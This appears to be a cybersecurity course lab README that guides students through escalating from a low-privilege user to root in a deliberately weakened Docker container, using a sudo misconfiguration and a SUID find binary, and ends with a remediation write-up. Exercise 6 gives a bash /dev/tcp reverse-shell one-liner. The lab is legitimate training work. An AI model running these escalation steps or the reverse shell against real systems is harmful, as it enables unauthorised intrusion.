# Lab: Attacking Endpoints

Course: SEC-100 (Cybersecurity Essentials) · Module 20 · Level 100

## Goal

Walk the **privilege-escalation** half of the host attack flow, hands-on, on a machine you own. You are
dropped onto a tiny Linux "workstation" as the low-privilege user `labuser` — as if you had just gained
a foothold with a weak credential — and your job is to **escalate to root and read a root-only flag**.
The container is seeded with two classic, deliberately-planted local privesc vectors (a `sudo`
misconfiguration and a SUID-root binary). You will enumerate the environment, find a vector, exploit it,
read the planted root flag, and then — as a concept exercise — catch a reverse shell from the container
to a listener on your own host.

This is a **safe, self-contained puzzle**. Nothing attacks any third party, no ports are published, and
no host directories are mounted. Run it **only on a computer you own.**

## Requirements

- Docker with the Compose plugin (`docker compose version`). First build needs internet to pull the
  pinned `debian:12.8-slim` base image and a handful of packages.
- A terminal. For Exercise 6 (optional) you need `nc` (netcat), which ships with macOS and most Linux.
- No special privileges on your host beyond being able to run Docker.

You do **not** need the `answers/` directory to solve this — everything you need is in `content.md` plus
the hints below.

## Files in this lab

| File                 | What it is                                                           |
|----------------------|----------------------------------------------------------------------|
| `Dockerfile`         | Builds the intentionally-weak endpoint (user, flags, two vectors)    |
| `docker-compose.yml` | Brings up one container, `m20-target`, with no published ports       |

> The Dockerfile is deliberately readable and *shows* the planted weaknesses and flag values — that is
> fine for a study lab. The exercise is to **find and exploit** them from inside as `labuser`, the way
> you would on a real host where you cannot see the build recipe. Try to solve each step before peeking.

## Setup

From this directory:

```bash
docker compose up -d --build     # build the image and start the container
```

Get a shell on the "workstation" as the low-privilege user:

```bash
docker compose exec target bash  # you land as labuser
id                               # confirm: uid=1000(labuser)
```

To reset the box to its original state at any time (wipes any changes you made inside):

```bash
docker compose down
docker compose up -d --build
```

## Topology

```
   ┌─────────────────────────┐          docker compose exec target bash
   │  YOUR HOST (own machine) │ ───────────────────────────────────────▶ lands as labuser
   │                          │
   │   optional: nc listener  │ ◀───── reverse shell (Ex. 6) ──── host.docker.internal
   │   on 127.0.0.1:4444      │                                         │
   └─────────────────────────┘                                         │
                                        ┌──────────────────────────────┴───┐
                                        │  m20-target  (debian:12.8-slim)   │
                                        │  hostname: workstation01          │
                                        │  user: labuser (uid 1000)         │
                                        │  goal: root → /root/flag.txt (600)│
                                        │  vector 1: sudo NOPASSWD awk      │
                                        │  vector 2: SUID-root backup-helper│
                                        │  NO published ports / NO volumes  │
                                        └───────────────────────────────────┘
```

---

## Exercises

Work in order; each builds on the last. A flag has the form `SEC100{...}`.

### Exercise 1 — Confirm your foothold (easy)

You have a shell as `labuser`. Before touching anything, answer the first question every attacker asks:
*who am I?*

- **Task:** inside the container, confirm your identity and read the **user flag** that proves you have a
  foothold.
- **Hint:** `id`, `whoami`, and the file `user_flag.txt` in `labuser`'s home directory.
- **Success:** you can state your uid/username and you have the user flag `SEC100{...}`.

### Exercise 2 — Confirm the goal is out of reach (easy)

The prize is `/root/flag.txt`. Prove to yourself that `labuser` cannot read it *yet* — this is the
boundary you must cross.

- **Task:** try to read `/root/flag.txt` and look at its permissions.
- **Hint:** `cat /root/flag.txt` (expect it to fail) and `ls -l /root/flag.txt`. What user owns it, and
  what are the permission bits?
- **Success:** you can explain *why* the read is denied (owner `root`, mode `600`).

### Exercise 3 — Enumerate for privilege-escalation vectors (medium)

Real privesc is enumeration, not magic. Sweep the host for the common Linux vectors from `content.md`.

- **Task:** gather the facts that reveal a way up. At minimum check:
  - what you may run via sudo,
  - which binaries are SUID (run as their owner, not you),
  - scheduled jobs and writable scripts.
- **Hint:**
  ```bash
  sudo -l                                   # what can I run as root?
  find / -perm -4000 -type f 2>/dev/null    # SUID binaries
  ls -l /etc/crontab /etc/cron.* 2>/dev/null
  ```
  Two findings here are not part of a stock Debian install — one from `sudo -l`, one in the SUID list.
  Those are your vectors.
- **Success:** you can name **two** distinct privilege-escalation vectors on this host.

### Exercise 4 — Escalate via the sudo misconfiguration and read the root flag (medium)

One of your findings lets `labuser` run a text-processing tool as root. A tool that can run *other*
commands is a tool that can give you a root shell.

- **Task:** abuse the sudo rule you found to execute a command as root, and read `/root/flag.txt`.
- **Hint:** `sudo -l` named a specific program. Which one, from `content.md`'s list, can execute an
  arbitrary command for you? Check **GTFOBins** for that program's "sudo" entry — the pattern is "run a
  shell / system command from inside the tool". You do not need the password (`NOPASSWD`).
- **Success condition:** you retrieve the root flag `SEC100{...}` from `/root/flag.txt`. (This is the
  measurable win — the exact string is in `answers/` if you need to confirm.)

### Exercise 5 — Escalate a second way, via the SUID binary (hard)

Good testers find *more than one* path. Your SUID finding from Exercise 3 is a privileged copy of a
common search tool.

- **Task:** use the SUID-root binary to run a command as root (effective uid 0) and read the root flag
  again — *without* using sudo this time.
- **Hint:** the binary behaves exactly like the tool it was copied from, and that tool can run commands
  via an `-exec` action. Because the SUID bit is set, that action runs as root. You may need to start the
  spawned shell so it **keeps** the elevated privilege (think `/bin/sh -p`). GTFOBins' "SUID" entry for
  that tool shows the exact invocation. Mind the order of `find`'s actions.
- **Success condition:** you read `/root/flag.txt` again, and `id` from the spawned context shows
  `euid=0(root)`.

### Exercise 6 — Catch a reverse shell, container → your host (concept, optional)

This demonstrates the foothold/shell idea from `content.md` entirely on your own machine: the container
is the "target", your host is the "attacker".

- **Setup — on YOUR host**, start a listener in one terminal:
  ```bash
  nc -lvnp 4444          # Linux
  # macOS:  nc -l 4444
  ```
- **Task — inside the container** (in another terminal, `docker compose exec target bash`), connect back
  to your listener using bash's built-in `/dev/tcp`:
  ```bash
  bash -i >& /dev/tcp/host.docker.internal/4444 0>&1
  ```
- **Hint:** `host.docker.internal` resolves to your host from inside the container (the compose file maps
  it). When the listener prints a prompt, type `id` — you are typing into a shell that is *running in the
  container* but *controlled from your host*. That is a reverse shell. (For extra insight, run the
  connect-back from inside a root shell you got in Ex. 4/5 and note the listener now has root.)
- **Success condition:** your `nc` listener receives the shell and your typed `id` returns output from
  the container.

### Exercise 7 — Capstone: report and remediate (hard)

You have rooted the box two ways. Now switch to the defender's chair.

- **Task:** write a short note (a few lines in a scratch file on your host) that, for **each** vector:
  names the misconfiguration, states the single line in the `Dockerfile` that created it, and gives the
  concrete fix. Then confirm your understanding of least privilege: which *one* change would you make
  first if you could only make one, and why?
- **Hint:** re-read "Detection and mitigation" in `content.md`. For the sudo vector, think about *which
  binaries* should never appear in a sudoers rule. For the SUID vector, think about `find / -perm -4000`
  as an *audit* tool, not just an attack tool.
- **Success:** your note identifies both vectors, their fixes (tighten/remove the sudoers rule; remove
  the SUID bit / the rogue binary), and a defensible "fix this first" choice. A model write-up is in
  `answers/`.

---

## Teardown

From this directory:

```bash
docker compose down                       # stop and remove the container + network
docker image rm sec100-m20-target:1.0     # optional: remove the built image
docker image rm debian:12.8-slim          # optional: reclaim the base image
```

No volumes or host mounts exist, so `docker compose down` returns your host to its original state. Any
changes you made *inside* the container are discarded with it.

## Reminder

Everything here runs against a container **you built on a machine you own**. The techniques are illegal
against systems you are not explicitly authorised to test. Keep them in the lab.
